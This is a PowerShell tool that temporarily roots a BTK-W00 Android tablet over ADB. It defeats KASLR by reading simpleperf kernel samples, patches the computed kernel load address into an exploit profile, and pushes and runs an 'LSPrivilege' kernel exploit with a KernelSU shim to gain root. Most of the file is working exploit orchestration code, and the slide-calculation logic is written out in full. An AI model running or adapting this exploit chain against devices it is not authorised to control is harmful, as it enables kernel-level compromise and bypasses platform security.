#requires -Version 5.0
<#
BTK-W00 temporary root tool (Windows / ADB / BakaSU late-load).
Licensed under GPL-3.0. See LICENSE and THIRD_PARTY_NOTICES.md.

One exploit attempt per clean boot. The tool:
  1. verifies a BTK-W00 is connected and not already rooted;
  2. measures the KASLR slide with simpleperf;
  3. patches the proven base profile's kernel_phys_load field;
  4. pushes the LSPrivilege exploit, W4 root script and BakaSU assets;
  5. runs the exploit once through adb shell -t (PTY);
  6. waits for the root script and verifies BakaSU su.

Modules already installed in /data/adb/modules can be re-activated afterwards
with Activate-Modules.bat (libksud soft-reboot).
#>
param(
    [string]$Serial = '',
    [switch]$PrepareOnly,
    [switch]$Force,
    [switch]$ActivateOnly,
    [switch]$SelfTest
)

$ErrorActionPreference = 'Stop'
try { [Console]::OutputEncoding = [System.Text.Encoding]::UTF8 } catch {}

$script:ScriptDir = $PSScriptRoot
$script:AssetsDir = Join-Path $PSScriptRoot 'assets'
$script:GeneratedDir = Join-Path $PSScriptRoot 'generated'
$script:AdbPath = $null
$script:BootMarker = '/data/local/tmp/btk_root_tool_boot'
$script:BaseProfile = Join-Path $script:AssetsDir 'btk_profile_base.bin'
$script:ThemeDevice = 'BTK'

$nativeSource = @'
using System;
using System.Collections.Generic;
using System.Globalization;
using System.Text.RegularExpressions;

public class BtkSlideResult {
    public bool Ok;
    public ulong Slide;
    public int IpCount;
    public string Message = "";
}

public class BtkProfileResult {
    public bool Ok;
    public string Message = "";
    public byte[] Data;
    public ulong Load;
}

public static class BtkNative {
    public static BtkSlideResult FindSlide(string report) {
        var r = new BtkSlideResult();
        var ips = new HashSet<ulong>();
        foreach (var raw in report.Split('\n')) {
            if (!raw.Contains("kernel.kallsyms")) continue;
            var m = Regex.Match(raw, @"\[\+([0-9a-fA-F]{8,16})\]");
            if (!m.Success) continue;
            ulong v;
            if (ulong.TryParse(m.Groups[1].Value, NumberStyles.HexNumber, CultureInfo.InvariantCulture, out v) && (v >> 48) == 0xffff) ips.Add(v);
        }
        r.IpCount = ips.Count;
        if (ips.Count == 0) { r.Message = "no kernel.kallsyms samples"; return r; }

        ulong text = 0xffffffc010000000UL;
        ulong etext = 0xffffffc011830000UL;
        ulong step = 0x200000UL;
        ulong lo = 0, hi = ulong.MaxValue;
        foreach (ulong v in ips) {
            if (v < etext || v < text) continue;
            ulong a = v - (etext - 1);
            ulong b = v - text;
            if (a > lo) lo = a;
            if (b < hi) hi = b;
        }
        if (lo == 0 || hi == ulong.MaxValue || lo > hi) { r.Message = "kernel IP range abnormal"; return r; }

        ulong start = ((lo + step - 1) / step) * step;
        var candidates = new List<ulong>();
        for (ulong s = start; s <= hi && candidates.Count < 20; s += step) {
            if (s >= 0x1000000000UL && s < 0x3000000000UL) candidates.Add(s);
            if (s > hi - step) break;
        }
        if (candidates.Count == 1) {
            r.Ok = true;
            r.Slide = candidates[0];
            return r;
        }
        r.Message = "candidate_count=" + candidates.Count;
        return r;
    }

    public static BtkProfileResult PatchProfile(byte[] baseData, ulong slide) {
        var r = new BtkProfileResult();
        if (baseData == null || baseData.Length < 1000) { r.Message = "base profile too small"; return r; }
        byte[] pattern = BitConverter.GetBytes(0x51d9a00000UL);
        int count = 0;
        int idx = -1;
        for (int i = 0; i <= baseData.Length - pattern.Length; i++) {
            bool match = true;
            for (int j = 0; j < pattern.Length; j++) {
                if (baseData[i + j] != pattern[j]) { match = false; break; }
            }
            if (match) {
                count++;
                if (idx < 0) idx = i;
            }
        }
        if (count != 1) { r.Message = "kernel_phys_load pattern count=" + count; return r; }
        ulong load = slide + 0x4090000000UL;
        byte[] lb = BitConverter.GetBytes(load);
        byte[] data = (byte[])baseData.Clone();
        Array.Copy(lb, 0, data, idx, 8);
        r.Ok = true;
        r.Load = load;
        r.Data = data;
        return r;
    }
}
'@

if (-not ('BtkNative' -as [type])) {
    Add-Type -TypeDefinition $nativeSource
}

function Write-Info {
    param([string]$Message)
    Write-Host "[*] $Message"
}

function Write-Ok {
    param([string]$Message)
    Write-Host "[+] $Message" -ForegroundColor Green
}

function Write-Warn {
    param([string]$Message)
    Write-Host "[!] $Message" -ForegroundColor Yellow
}

function Write-Err {
    param([string]$Message)
    Write-Host "[-] $Message" -ForegroundColor Red
}

function Find-Adb {
    $candidates = @()
    $candidates += (Join-Path $PSScriptRoot 'platform-tools\adb.exe')
    $candidates += (Join-Path $PSScriptRoot 'adb.exe')
    $candidates += (Join-Path (Split-Path -Parent $PSScriptRoot) 'hwt-installer\platform-tools\adb.exe')
    try {
        $cmd = Get-Command adb.exe -ErrorAction Stop
        if ($cmd.Source) { $candidates += $cmd.Source }
    } catch {}
    foreach ($p in $candidates) {
        if ($p -and (Test-Path -LiteralPath $p -PathType Leaf)) {
            $script:AdbPath = (Resolve-Path -LiteralPath $p).Path
            return
        }
    }
    throw '找不到 adb.exe（btk-root\platform-tools 不完整）。'
}

function ConvertTo-ProcessArg {
    param([string]$Value)
    if ($null -eq $Value) { return '""' }
    if ($Value -notmatch '[\s"]') { return $Value }
    $escaped = $Value -replace '(\\*)"', '$1$1\"'
    $escaped = $escaped -replace '(\\+)$', '$1$1'
    return '"' + $escaped + '"'
}

function Invoke-Adb {
    param(
        [string]$Serial = '',
        [string[]]$AdbArgs = @(),
        [int]$TimeoutSec = 30,
        [switch]$AllowFail
    )
    if (-not $script:AdbPath) { throw 'adb 路径未初始化。' }
    $argv = @()
    if ($Serial) {
        $argv += '-s'
        $argv += $Serial
    }
    $argv += $AdbArgs
    $argLine = ($argv | ForEach-Object { ConvertTo-ProcessArg ([string]$_) }) -join ' '

    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $script:AdbPath
    $psi.Arguments = $argLine
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true
    $psi.StandardOutputEncoding = [System.Text.Encoding]::UTF8
    $psi.StandardErrorEncoding = [System.Text.Encoding]::UTF8

    $proc = New-Object System.Diagnostics.Process
    $proc.StartInfo = $psi
    $null = $proc.Start()
    $outTask = $proc.StandardOutput.ReadToEndAsync()
    $errTask = $proc.StandardError.ReadToEndAsync()
    if (-not $proc.WaitForExit($TimeoutSec * 1000)) {
        try { $proc.Kill() } catch {}
        throw "adb 命令超时（${TimeoutSec}s）：$argLine"
    }
    $stdout = $outTask.Result
    $stderr = $errTask.Result
    $code = $proc.ExitCode
    $proc.Dispose()
    $text = (($stdout + $stderr) -replace "`r`n", "`n").Trim()
    if ($code -ne 0 -and -not $AllowFail) {
        throw "adb 执行失败 (exit=$code)：$text"
    }
    return [pscustomobject]@{ Code = [int]$code; Output = $text }
}

function Get-AdbDevices {
    $res = Invoke-Adb -AdbArgs @('devices', '-l') -TimeoutSec 15 -AllowFail:$true
    $devices = @()
    foreach ($line in ($res.Output -split "`n")) {
        if ($line -match '^(\S+)\s+device(\s|$)') {
            $serial = $Matches[1]
            $model = ''
            if ($line -match 'model:(\S+)') { $model = $Matches[1] }
            $devices += [pscustomobject]@{ Serial = $serial; Model = $model }
        }
    }
    return @($devices)
}

function Get-Prop {
    param([string]$Serial, [string]$Name, [int]$TimeoutSec = 10)
    $r = Invoke-Adb -Serial $Serial -AdbArgs @('shell', "getprop $Name") -TimeoutSec $TimeoutSec -AllowFail:$true
    return $r.Output.Trim()
}

function Test-Root {
    param([string]$Serial, [int]$TimeoutSec = 5)
    try {
        $r = Invoke-Adb -Serial $Serial -AdbArgs @('shell', 'su -c id') -TimeoutSec $TimeoutSec -AllowFail:$true
        return [bool]($r.Output -match '(^|\s)uid=0\b')
    } catch {
        return $false
    }
}

function Get-BootId {
    param([string]$Serial, [int]$TimeoutSec = 10)
    $r = Invoke-Adb -Serial $Serial -AdbArgs @('shell', 'cat /proc/sys/kernel/random/boot_id') -TimeoutSec $TimeoutSec -AllowFail:$true
    return $r.Output.Trim()
}

function Wait-BootCompleted {
    param([string]$Serial, [int]$TimeoutSec = 120)
    $deadline = (Get-Date).AddSeconds($TimeoutSec)
    while ((Get-Date) -lt $deadline) {
        try {
            $v = Get-Prop -Serial $Serial -Name 'sys.boot_completed' -TimeoutSec 5
            if ($v -eq '1') { return $true }
        } catch {}
        Start-Sleep -Seconds 2
    }
    return $false
}

function Resolve-BtkDevice {
    param([string]$Preferred = '')
    $devices = @(Get-AdbDevices)
    if ($devices.Count -eq 0) {
        throw '未检测到 ADB 设备。请连接 BTK-W00 并打开 USB 调试。'
    }
    $serial = ''
    if ($Preferred) {
        $hit = @($devices | Where-Object { $_.Serial -eq $Preferred })
        if ($hit.Count -eq 0) { throw "找不到设备 $Preferred" }
        $serial = $hit[0].Serial
    } else {
        $btk = @($devices | Where-Object { $_.Model -match 'BTK' -or $_.Serial -match '^MEE' })
        if ($btk.Count -eq 1) {
            $serial = $btk[0].Serial
        } elseif ($btk.Count -gt 1) {
            throw '检测到多个疑似 BTK 设备，请用 -Serial <序列号> 指定。'
        } else {
            $list = ($devices | ForEach-Object { $_.Serial + '/' + $_.Model }) -join ', '
            throw "未检测到 BTK-W00。当前设备：$list（已停止，不会操作其他设备）。"
        }
    }
    $model = Get-Prop -Serial $serial -Name 'ro.product.model' -TimeoutSec 10
    $device = Get-Prop -Serial $serial -Name 'ro.product.device' -TimeoutSec 10
    if (($model -notmatch 'BTK') -and ($device -notmatch 'BTK|HWBTK')) {
        throw "设备 $serial 看起来不是 BTK-W00（model=$model, device=$device），已停止。"
    }
    return $serial
}

function Get-BytesSha256 {
    param([byte[]]$Data)
    $sha = [System.Security.Cryptography.SHA256]::Create()
    try {
        return (($sha.ComputeHash($Data) | ForEach-Object { $_.ToString('x2') }) -join '')
    } finally {
        $sha.Dispose()
    }
}

function Install-BakaSuManager {
    param([string]$Serial)
    $pm = Invoke-Adb -Serial $Serial -AdbArgs @('shell', 'pm path com.resukisu.resukisu') -TimeoutSec 15 -AllowFail:$true
    if ($pm.Output -match 'package:') {
        Write-Info 'BakaSU Manager 已安装。'
        return
    }
    $apk = Join-Path $script:AssetsDir 'BakaSU.apk'
    if (-not (Test-Path -LiteralPath $apk -PathType Leaf)) {
        throw "缺少 BakaSU Manager APK：$apk"
    }
    Write-Info '安装 BakaSU Manager...'
    $res = Invoke-Adb -Serial $Serial -AdbArgs @('install', '-r', $apk) -TimeoutSec 120
    if ($res.Output -notmatch 'Success') {
        throw "BakaSU Manager 安装失败：$($res.Output)"
    }
    Write-Ok 'BakaSU Manager 安装完成。'
}

function Measure-Slide {
    param([string]$Serial)
    for ($attempt = 1; $attempt -le 3; $attempt++) {
        Write-Info "测量 KASLR slide（第 $attempt 次）..."
        $recordCmd = 'simpleperf record -e cpu-cycles -f 4000 --duration 2 -o /data/local/tmp/perf_btk_root.data -- /system/bin/dd if=/dev/zero of=/dev/null bs=1048576 count=100000'
        $null = Invoke-Adb -Serial $Serial -AdbArgs @('shell', $recordCmd) -TimeoutSec 30
        $report = Invoke-Adb -Serial $Serial -AdbArgs @('shell', 'simpleperf report -i /data/local/tmp/perf_btk_root.data') -TimeoutSec 30
        $res = [BtkNative]::FindSlide($report.Output)
        if ($res.Ok) {
            Write-Ok ("KASLR slide=0x{0:x}（{1} 个 kernel IP）" -f $res.Slide, $res.IpCount)
            return [uint64]$res.Slide
        }
        Write-Warn ("本次无法唯一确定 slide：$($res.Message)（IP=$($res.IpCount)），2 秒后重试...")
        Start-Sleep -Seconds 2
    }
    throw 'KASLR slide 测量失败；未执行漏洞利用。'
}

function New-PatchedProfile {
    param([uint64]$Slide)
    if (-not (Test-Path -LiteralPath $script:BaseProfile -PathType Leaf)) {
        throw "缺少 profile 基准文件：$($script:BaseProfile)"
    }
    $base = [System.IO.File]::ReadAllBytes($script:BaseProfile)
    $res = [BtkNative]::PatchProfile($base, $Slide)
    if (-not $res.Ok) { throw "生成 profile 失败：$($res.Message)" }
    if (-not (Test-Path -LiteralPath $script:GeneratedDir -PathType Container)) {
        $null = New-Item -ItemType Directory -Path $script:GeneratedDir
    }
    $path = Join-Path $script:GeneratedDir 'btk_profile_w4.bin'
    [System.IO.File]::WriteAllBytes($path, $res.Data)
    $sha = Get-BytesSha256 -Data $res.Data
    Write-Ok ("profile 已生成：load=0x{0:x} sha256={1}" -f $res.Load, $sha)
    return [pscustomobject]@{ Path = $path; Sha256 = $sha; Load = $res.Load }
}

function Push-RootAssets {
    param([string]$Serial, [string]$ProfilePath)
    $required = @(
        'lsprivilege',
        'btk_root_script_w4.sh',
        'btk_rootd',
        'btk_kernelsu_shim_v3.ko',
        'libksud.so'
    )
    foreach ($name in $required) {
        $p = Join-Path $script:AssetsDir $name
        if (-not (Test-Path -LiteralPath $p -PathType Leaf)) { throw "缺少 assets\$name" }
    }

    Write-Info '准备设备目录...'
    $null = Invoke-Adb -Serial $Serial -AdbArgs @('shell', 'mkdir -p /data/local/tmp/btk_late /data/local/tmp/btkhome2') -TimeoutSec 15

    $pushes = @(
        @{ Local = (Join-Path $script:AssetsDir 'lsprivilege'); Remote = '/data/local/tmp/lsprivilege_dbg6' },
        @{ Local = $ProfilePath; Remote = '/data/local/tmp/btk_profile_w4.bin' },
        @{ Local = (Join-Path $script:AssetsDir 'btk_rootd'); Remote = '/data/local/tmp/btk_rootd' },
        @{ Local = (Join-Path $script:AssetsDir 'libksud.so'); Remote = '/data/local/tmp/btk_late/libksud.so' },
        @{ Local = (Join-Path $script:AssetsDir 'btk_kernelsu_shim_v3.ko'); Remote = '/data/local/tmp/btk_late/btk_kernelsu_shim_v3.ko' },
        @{ Local = (Join-Path $script:AssetsDir 'btk_root_script_w4.sh'); Remote = '/data/local/tmp/btkhome2/.lsprivilege_root.sh' }
    )
    foreach ($item in $pushes) {
        Write-Info ("推送 " + [System.IO.Path]::GetFileName($item.Local) + ' -> ' + $item.Remote)
        $null = Invoke-Adb -Serial $Serial -AdbArgs @('push', $item.Local, $item.Remote) -TimeoutSec 60
    }

    $chmodCmd = 'chmod 755 /data/local/tmp/lsprivilege_dbg6 /data/local/tmp/btk_rootd /data/local/tmp/btk_late/libksud.so; chmod 644 /data/local/tmp/btk_profile_w4.bin /data/local/tmp/btk_late/btk_kernelsu_shim_v3.ko; chmod 0555 /data/local/tmp/btkhome2/.lsprivilege_root.sh'
    $null = Invoke-Adb -Serial $Serial -AdbArgs @('shell', $chmodCmd) -TimeoutSec 15
    Write-Ok '设备端文件与权限准备完成。'
}

function Read-RootScriptLog {
    param([string]$Serial)
    try {
        $cmd = "su -c 'cat /data/local/tmp/btk_late/root_script.log 2>/dev/null'"
        $r = Invoke-Adb -Serial $Serial -AdbArgs @('shell', $cmd) -TimeoutSec 5 -AllowFail:$true
        return $r.Output
    } catch {
        return ''
    }
}

function Start-AdbShellPty {
    param([string]$Serial, [string]$Command)
    $argLine = "-s $Serial shell -t " + (ConvertTo-ProcessArg $Command)
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $script:AdbPath
    $psi.Arguments = $argLine
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true
    $psi.StandardOutputEncoding = [System.Text.Encoding]::UTF8
    $psi.StandardErrorEncoding = [System.Text.Encoding]::UTF8
    $proc = New-Object System.Diagnostics.Process
    $proc.StartInfo = $psi
    $null = $proc.Start()
    return [pscustomobject]@{
        Proc = $proc
        OutTask = $proc.StandardOutput.ReadToEndAsync()
        ErrTask = $proc.StandardError.ReadToEndAsync()
    }
}

function Wait-ExploitRoot {
    param(
        [string]$Serial,
        [string]$BootId,
        [pscustomobject]$Exploit,
        [int]$TimeoutSec = 150
    )
    $start = Get-Date
    $deadline = $start.AddSeconds($TimeoutSec)
    $lastPrint = [DateTime]::MinValue
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 1
        $online = $true
        try {
            $cur = Invoke-Adb -Serial $Serial -AdbArgs @('shell', 'cat /proc/sys/kernel/random/boot_id') -TimeoutSec 4 -AllowFail:$true
            if ($cur.Code -ne 0 -or -not $cur.Output) {
                $online = $false
            } elseif ($cur.Output.Trim() -ne $BootId) {
                throw '设备在漏洞利用过程中重启（boot_id 已改变），root 失败。'
            }
        } catch {
            if ($_.Exception.Message -match 'boot_id') { throw }
            $online = $false
        }
        if ($online -and (Test-Root -Serial $Serial -TimeoutSec 4)) {
            $log = ''
            for ($i = 0; $i -lt 12; $i++) {
                $log = Read-RootScriptLog -Serial $Serial
                if ($log -match 'late_rc=0' -and $log -match 'insmod_rc=0') {
                    return [pscustomobject]@{ Ok = $true; Log = $log }
                }
                Start-Sleep -Milliseconds 500
                if (-not (Test-Root -Serial $Serial -TimeoutSec 3)) { break }
            }
            if ($log -match 'insmod_rc=0') {
                return [pscustomobject]@{ Ok = $true; Log = $log }
            }
        }
        if (((Get-Date) - $lastPrint).TotalSeconds -ge 5) {
            Write-Info ("等待 root 完成（{0}s）..." -f [int]((Get-Date) - $start).TotalSeconds)
            $lastPrint = Get-Date
        }
    }
    return [pscustomobject]@{ Ok = $false; Log = '' }
}

function Stop-ExploitProcess {
    param([pscustomobject]$Exploit)
    if (-not $Exploit -or -not $Exploit.Proc) { return }
    try {
        if (-not $Exploit.Proc.HasExited) {
            $Exploit.Proc.Kill()
            Start-Sleep -Milliseconds 300
        }
    } catch {}
    try { $Exploit.Proc.Dispose() } catch {}
}

function Invoke-ActivateModules {
    param([string]$Serial)
    Write-Info '检查 BakaSU su...'
    if (-not (Test-Root -Serial $Serial -TimeoutSec 8)) {
        throw '设备当前没有 root。请先运行 Root-BTK.bat 完成临时 root。'
    }
    $mods = Invoke-Adb -Serial $Serial -AdbArgs @('shell', "su -c 'ls /data/adb/modules 2>/dev/null'") -TimeoutSec 10 -AllowFail:$true
    if ($mods.Output -notmatch 'zygisk|zygisksu|lsposed') {
        Write-Warn '未发现已安装的 LSPosed/Zygisk 模块，跳过软重启。'
        return
    }
    $bootId = Get-BootId -Serial $Serial
    Write-Info '通过 libksud.so soft-reboot 重启 Android 框架以激活已有模块...'
    $cmd = "su -c '/data/local/tmp/btk_late/libksud.so soft-reboot'"
    $null = Invoke-Adb -Serial $Serial -AdbArgs @('shell', $cmd) -TimeoutSec 30 -AllowFail:$true
    Start-Sleep -Seconds 3
    Write-Info '等待设备重新上线并完成启动...'
    $deadline = (Get-Date).AddSeconds(150)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 2
        try {
            $devices = @(Get-AdbDevices)
            if (@($devices | Where-Object { $_.Serial -eq $Serial }).Count -eq 0) { continue }
            $bc = Get-Prop -Serial $Serial -Name 'sys.boot_completed' -TimeoutSec 5
            if ($bc -eq '1' -and (Test-Root -Serial $Serial -TimeoutSec 5)) {
                $nowBoot = Get-BootId -Serial $Serial
                if ($nowBoot -eq $bootId) {
                    Write-Ok '模块激活完成，BakaSU su 可用。'
                    return
                }
            }
        } catch {}
    }
    throw '软重启后未能重新连接或 root 未恢复。请在 BakaSU Manager 中确认状态。'
}

function Invoke-SelfTest {
    $sample = Join-Path $script:AssetsDir 'sample_perf_report.txt'
    if (-not (Test-Path -LiteralPath $sample -PathType Leaf)) {
        Write-Err '缺少 assets\sample_perf_report.txt'
        return 1
    }
    if (-not (Test-Path -LiteralPath $script:BaseProfile -PathType Leaf)) {
        Write-Err '缺少 assets\btk_profile_base.bin'
        return 1
    }
    $ok = $true
    $report = [System.IO.File]::ReadAllText($sample, [System.Text.Encoding]::UTF8)
    $slideRes = [BtkNative]::FindSlide($report)
    if ($slideRes.Ok -and $slideRes.Slide -eq [uint64]0x1149a00000) {
        Write-Ok ("SelfTest: KASLR 解析 = 0x{0:x}（{1} 个 IP）" -f $slideRes.Slide, $slideRes.IpCount)
    } else {
        Write-Err ("SelfTest: KASLR 解析失败（{0}, IP={1}）" -f $slideRes.Message, $slideRes.IpCount)
        $ok = $false
    }
    $base = [System.IO.File]::ReadAllBytes($script:BaseProfile)
    $cases = @(
        @{ Slide = [uint64]0x1149a00000; Sha = '19244dcce3ded40a48f43e305141250dbe57b468915cd7ba43f2e3a108b7ae07' },
        @{ Slide = [uint64]0x2f7f400000; Sha = '147bff4379ef86f239f4339d89bae404711792bfbcfd495edf37cbfd1becd326' }
    )
    foreach ($case in $cases) {
        $pr = [BtkNative]::PatchProfile($base, [uint64]$case.Slide)
        if (-not $pr.Ok) {
            Write-Err "SelfTest: profile 补丁失败 $($pr.Message)"
            $ok = $false
            continue
        }
        $sha = Get-BytesSha256 -Data $pr.Data
        if ($sha -eq $case.Sha) {
            Write-Ok ("SelfTest: slide=0x{0:x} profile sha256 匹配" -f $case.Slide)
        } else {
            Write-Err ("SelfTest: slide=0x{0:x} profile sha256 不匹配：{1}" -f $case.Slide, $sha)
            $ok = $false
        }
    }
    if ($ok) { Write-Ok 'SelfTest: PASS'; return 0 }
    Write-Err 'SelfTest: FAIL'; return 1
}

function Run-RootFlow {
    Initialize-AdbPath
    $serial = Resolve-BtkDevice -Preferred $Serial

    if ($ActivateOnly) {
        Invoke-ActivateModules -Serial $serial
        return 0
    }

    if (Test-Root -Serial $serial -TimeoutSec 6) {
        Write-Ok '设备已经 root（su 可用），无需再次执行漏洞利用。'
        return 0
    }

    if (-not (Wait-BootCompleted -Serial $serial -TimeoutSec 90)) {
        throw '等待 sys.boot_completed=1 超时。'
    }
    $bootId = Get-BootId -Serial $serial
    if (-not $bootId) { throw '无法读取 boot_id。' }

    $marker = (Invoke-Adb -Serial $serial -AdbArgs @('shell', "cat $($script:BootMarker) 2>/dev/null") -TimeoutSec 8 -AllowFail:$true).Output.Trim()
    if ($marker -eq $bootId) {
        throw '本次开机已经尝试过 root（同一 boot_id 有尝试标记）。请重启平板后再试，避免同一 boot 重复触发。'
    }

    Install-BakaSuManager -Serial $serial
    $slide = Measure-Slide -Serial $serial
    $profile = New-PatchedProfile -Slide $slide
    Push-RootAssets -Serial $serial -ProfilePath $profile.Path

    $deviceCmd = 'LSPRIVILEGE_HOME=/data/local/tmp/btkhome2 /data/local/tmp/lsprivilege_dbg6 --load-prebuilt-profile /data/local/tmp/btk_profile_w4.bin --force-attack'
    if ($PrepareOnly) {
        Write-Ok '准备完成（未执行漏洞利用）。'
        Write-Host ''
        Write-Host '手动执行命令：'
        Write-Host ("  adb -s {0} shell -t `"{1}`"" -f $serial, $deviceCmd)
        Write-Host ('生成 profile：' + $profile.Path)
        return 0
    }

    Write-Host ''
    Write-Warn '即将执行一次临时 root 漏洞利用。风险：可能失败、触发重启或内核崩溃。'
    Write-Warn '同一 boot 只能尝试一次；执行期间不要断开 USB 或重启设备。'
    if (-not $Force) {
        $answer = Read-Host '确认继续请输入 YES'
        if ($answer -ne 'YES') {
            Write-Warn '已取消。'
            return 2
        }
    }

    $bootCheck = Get-BootId -Serial $serial
    if ($bootCheck -ne $bootId) {
        throw '准备期间设备重启，KASLR slide 已变化。请重新运行本工具。'
    }
    $null = Invoke-Adb -Serial $serial -AdbArgs @('shell', "echo $bootId > $($script:BootMarker)") -TimeoutSec 8

    Write-Info '启动漏洞利用（adb shell -t）...'
    $exploit = Start-AdbShellPty -Serial $serial -Command $deviceCmd
    $result = Wait-ExploitRoot -Serial $serial -BootId $bootId -Exploit $exploit -TimeoutSec 150
    Stop-ExploitProcess -Exploit $exploit

    if (-not $result.Ok) {
        Write-Err '本次 root 未成功。请等待设备稳定；同一 boot 不要再次运行，重启后再试。'
        return 2
    }

    Write-Ok 'root 成功：BakaSU su 可用。'
    try {
        $id = Invoke-Adb -Serial $serial -AdbArgs @('shell', 'su -c id') -TimeoutSec 8
        Write-Host ("  " + $id.Output)
        $mods = Invoke-Adb -Serial $serial -AdbArgs @('shell', 'su -c "grep -i kernelsu /proc/modules"') -TimeoutSec 8 -AllowFail:$true
        if ($mods.Output) { Write-Host ("  " + $mods.Output) }
    } catch {}
    Write-Host ''
    Write-Info '如需重新激活已安装的 LSPosed/Zygisk 模块，请运行 Activate-Modules.bat（会软重启 Android 框架）。'
    Write-Info '重启平板后 root 会失效，需重新运行本工具。'
    return 0
}

function Initialize-AdbPath {
    Find-Adb
}

$exitCode = 0
try {
    Write-Host '=============================================' -ForegroundColor Cyan
    Write-Host '  BTK-W00 临时 Root 工具（ADB + BakaSU）' -ForegroundColor Cyan
    Write-Host '=============================================' -ForegroundColor Cyan
    if ($SelfTest) {
        $exitCode = Invoke-SelfTest
    } else {
        $exitCode = Run-RootFlow
    }
} catch {
    Write-Err $_.Exception.Message
    $exitCode = 1
}
exit $exitCode
